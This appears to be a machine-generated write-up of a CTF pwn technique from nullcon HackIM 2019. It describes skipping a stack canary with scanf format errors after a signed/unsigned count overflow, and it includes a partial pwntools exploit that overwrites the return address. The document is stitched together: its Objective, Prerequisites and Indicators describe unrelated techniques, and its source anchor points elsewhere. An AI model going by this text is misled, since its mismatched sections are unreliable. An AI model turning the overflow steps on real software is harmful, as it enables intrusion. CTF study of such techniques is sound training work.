# CTF Pwn - Overflow Basics - scanf Format-Error Skip for Canary Preservation (nullcon HackIM 2019)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-41880E107A948031`
> Repository: ljagiello/ctf-skills
> Original path: ctf-pwn/overflow-basics.md
> Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/overflow-basics.md#struct-pointer-overwrite-heap-menu-challenges
> License: MIT
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** CTF Skills
**Difficulty:** 

## Description

(babypwn): coin_count is compared as signed ((char)count > 20 rejects only positive overflow) but iterated as unsigned (for (uint8_t i = 0; i < count; ++i)). Sending 128 passes the check yet loops 128 times, walking past a 20-slot int array, the stack canary, saved RBP, and saved RIP. The standard "leak the canary with the same bug" trick fails because the vulnerable printf fires only after the overflow loop. Instead, feed scanf an invalid-but-format-conforming token on the two canary iterations so scanf returns error without consuming input and without writing — the canary stays intact while subsequent iterations continue writing past it.

## Concept

(babypwn): coin_count is compared as signed ((char)count > 20 rejects only positive overflow) but iterated as unsigned (for (uint8_t i = 0; i < count; ++i)). Sending 128 passes the check yet loops 128 times, walking past a 20-slot int array, the stack canary, saved RBP, and saved RIP. The standard "leak the canary with the same bug" trick fails because the vulnerable printf fires only after the overflow loop. Instead, feed scanf an invalid-but-format-conforming token on the two canary iterations so scanf returns error without consuming input and without writing — the canary stays intact while subsequent iterations continue writing past it.

## Objective

Apply the documented PIE Same-Page Function Pivot via Single-Byte Overwrite (P.W.N. CTF 2018) technique when a challenge shows the same pattern.

## Prerequisites

- Modern Ubuntu/glibc requires 16-byte stack alignment before call instructions. Symptoms of misalignment: SIGSEGV in movaps instruction (SSE requires alignment) Crash inside libc functions (printf, system, etc.) Fix: Add extra ret gadget before your ROP chain:

## Validation Notes

Extracted from a public technique handbook; not independently reproduced or executed in a challenge environment.

## Indicators

- Menu-based programs with create/modify/delete/view operations on structs containing both data buffers and pointers. The modify/edit function reads more bytes than the data buffer,
- Struct Pointer Overwrite (Heap Menu Challenges)
- (ByteCrusher): A string processing function walks input buffer with configurable stride (rate). When rate exceeds buffer size, it skips over the null terminator and reads adjacent
- OOB Read via Stride/Rate Leak (DiceCTF 2026)
- Server calls fork() for each connection. The child process inherits the same canary value. Brute-force the canary one byte at a time — each wrong byte crashes the child, but the pa
- Stack Canary Byte-by-Byte Brute Force on Forking Servers
- Custom network protocols that echo data based on a length field in the request header can leak stack memory when the length exceeds the actual data sent (similar to Heartbleed).
- Protocol Length Field Stack Bleeding (EKOPARTY CTF 2016)
- (PCAP Trap): Custom file parser (e.g., PCAP, image, archive) allocates a fixed-size stack buffer but allows input records with lengths exceeding the buffer. A memcpy copies the ful
- Parser Stack Overflow via Unchecked memcpy Length (MetaCTF Flash 2026)
- Stack canaries always end with a null byte (the low byte is \x00) to prevent string-based leaks. If an overflow allows overwriting just that null byte with a non-null character, pu
- Stack Canary Null-Byte Overwrite Leak (CSAW 2017)
- A MAC or auth token check extracts n (comparison length) from a user-supplied field and then calls strncmp(expected, supplied, n). When n == 0, strncmp returns 0 regardless of inpu
- Empty-Token strncmp(n=0) MAC Bypass (UCSB iCTF 2018)
- read(0, buf, 0x80) overflows into the saved return address by exactly one byte (off-by-one in the read size). Overwriting only the LSB keeps the high bytes intact, so you land a fe
- Return Address LSB Overwrite + read() Chaining (TUCTF 2018)
- glibc stack canaries always start with 0x00 so that strcpy/printf("%s") stops immediately. Send exactly buf_size + 1 bytes; the puts() echo passes the canary's leading null and pri
- Canary Trailing-Byte Leak via Padding One Byte Past Null (hxp 2018)
- Vulnerable function reads an index v2, checks v2 <= 0xfc, and writes 0xC bytes at array[12 * v2]. The check covers the *index*, not the *computed byte offset*. Pick v2 so 12 * v2 l
- Index-Only Bounds Check + Stride OOB Write (P.W.N. CTF 2018)
- if (v5 <= 31) array[v5] = value; compiles to a *signed* comparison. Passing -1, -2, ... passes the check and writes backward into preceding memory — typically the GOT or adjacent g
- Signed Index Negative OOB to Preceding GOT (P.W.N. CTF 2018)
- Binary is PIE but two functions live in the same 4 KiB page: fread_callback at base + 0x11BC and shell() at base + 0x11A9. Page-relative offsets are fixed by the linker, so overwri
- PIE Same-Page Function Pivot via Single-Byte Overwrite (P.W.N. CTF 2018)
- (babypwn): coin_count is compared as signed ((char)count > 20 rejects only positive overflow) but iterated as unsigned (for (uint8_t i = 0; i < count; ++i)). Sending 128 passes the
- scanf Format-Error Skip for Canary Preservation (nullcon HackIM 2019)

## Tools

python, pwntools, file

## Phases

### analysis: Recognize scanf Format-Error Skip for Canary Preservation (nullcon HackIM 2019)

(babypwn): coin_count is compared as signed ((char)count > 20 rejects only positive overflow) but iterated as unsigned (for (uint8_t i = 0; i < count; ++i)). Sending 128 passes the check yet loops 128 times, walking past a 20-slot int array, the stack canary, saved RBP, and saved RIP. The standard "leak the canary with the same bug" trick fails because the vulnerable printf fires only after the overflow loop. Instead, feed scanf an invalid-but-format-conforming token on the two canary iterations so scanf returns error without consuming input and without writing — the canary stays intact while subsequent iterations continue writing past it.

### exploitation: scanf Format-Error Skip for Canary Preservation (nullcon HackIM 2019)

Apply the documented scanf format-error skip for canary preservation (nullcon hackim 2019) technique with challenge-specific parameters and inspect the result.

```python
from pwn import *

target.sendline('y')
target.sendline('2019')           # name
target.sendline('128')            # unsigned char > 20 passes signed check

# Leak libc via GOT addresses in the first 8 coin slots (%8$s in the format string)
target.sendline(str(0x600FA8))    # free@GOT lower 32 bits
target.sendline(str(0))           # free@GOT upper 32 bits
# ... repeat for puts / setbuf / printf ...

for i in range(14):               # pad to reach canary slot (22 writes in)
    target.sendline('1')
    target.sendline('2')

target.sendline('-')              # "-" matches "%d" prefix but can't be a number
target.sendline('-')              # scanf returns error, leaves canary untouched
target.sendline('0')              # saved libc_csu_init slot - scratch
target.sendline('0')
target.sendline(str(0x400806))    # return address -> main() for stage 2
target.sendline(str(0))
```

## Source

- Repository: `ljagiello/ctf-skills`
- Path: `ctf-pwn/overflow-basics.md`
- Commit: `b616f89fcc3ffe8a40fbb086429a3db2a3df0b32`
- URL: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/overflow-basics.md#struct-pointer-overwrite-heap-menu-challenges
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/overflow-basics.md
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/overflow-basics.md#oob-read-via-striderate-leak-dicectf-2026
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/overflow-basics.md#stack-canary-byte-by-byte-brute-force-on-forking-servers
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/overflow-basics.md#protocol-length-field-stack-bleeding-ekoparty-ctf-2016
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/overflow-basics.md#parser-stack-overflow-via-unchecked-memcpy-length-metactf-flash-2026
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/overflow-basics.md#stack-canary-null-byte-overwrite-leak-csaw-2017
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/overflow-basics.md#empty-token-strncmpn0-mac-bypass-ucsb-ictf-2018
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/overflow-basics.md#return-address-lsb-overwrite-read-chaining-tuctf-2018
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/overflow-basics.md#canary-trailing-byte-leak-via-padding-one-byte-past-null-hxp-2018
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/overflow-basics.md#index-only-bounds-check-stride-oob-write-pwn-ctf-2018
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/overflow-basics.md#signed-index-negative-oob-to-preceding-got-pwn-ctf-2018
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/overflow-basics.md#pie-same-page-function-pivot-via-single-byte-overwrite-pwn-ctf-2018
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/overflow-basics.md#scanf-format-error-skip-for-canary-preservation-nullcon-hackim-2019

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
